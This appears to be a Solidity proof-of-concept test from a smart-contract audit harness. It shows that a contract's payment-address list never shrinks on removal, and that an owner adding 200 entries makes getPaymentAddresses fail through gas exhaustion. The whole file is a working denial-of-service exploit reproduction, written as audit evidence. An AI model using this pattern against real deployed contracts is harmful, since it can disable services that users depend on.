// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L03_r1 is ExhibitHarness {
    uint256 private addrCounter;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Setup: owner registers a payment token (normal operation)
        address payToken = address(0xBEEF);
        blueprint.addPaymentAddress(payToken);

        // Calibration: measure gas of getPaymentAddresses at increasing array lengths
        uint256 gasAt10 = _measureGasAfterAdds(10);
        uint256 gasAt20 = _measureGasAfterAdds(10);
        uint256 gasAt40 = _measureGasAfterAdds(20);

        assertGt(gasAt20, gasAt10, "gas should grow with length");
        assertGt(gasAt40, gasAt20, "gas should grow with length");

        // Root cause: removePaymentAddress does not shrink the array
        uint256 lenBefore = blueprint.getPaymentAddresses().length;
        blueprint.removePaymentAddress(payToken);
        uint256 lenAfter = blueprint.getPaymentAddresses().length;
        assertEq(lenAfter, lenBefore, "array should not shrink on remove");

        // Attempt DoS probe: getPaymentAddresses should become uncallable
        bytes memory data = abi.encodeWithSelector(BlueprintCore.getPaymentAddresses.selector);
        bool okBefore = _probe("getPaymentAddresses_dos", address(blueprint), data);
        assertTrue(okBefore, "probe before should succeed");

        // Attacker (owner) adds many payment addresses
        _addManyPaymentAddresses(200);

        bool okAfter = _probe("getPaymentAddresses_dos", address(blueprint), data);
        assertFalse(okAfter, "getPaymentAddresses should be DoS'd");
    }

    function _measureGasAfterAdds(uint256 count) private returns (uint256) {
        _addManyPaymentAddresses(count);
        uint256 g = gasleft();
        blueprint.getPaymentAddresses();
        return g - gasleft();
    }

    function _addManyPaymentAddresses(uint256 count) private {
        for (uint256 i = 0; i < count; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + addrCounter)));
            addrCounter++;
        }
    }
}
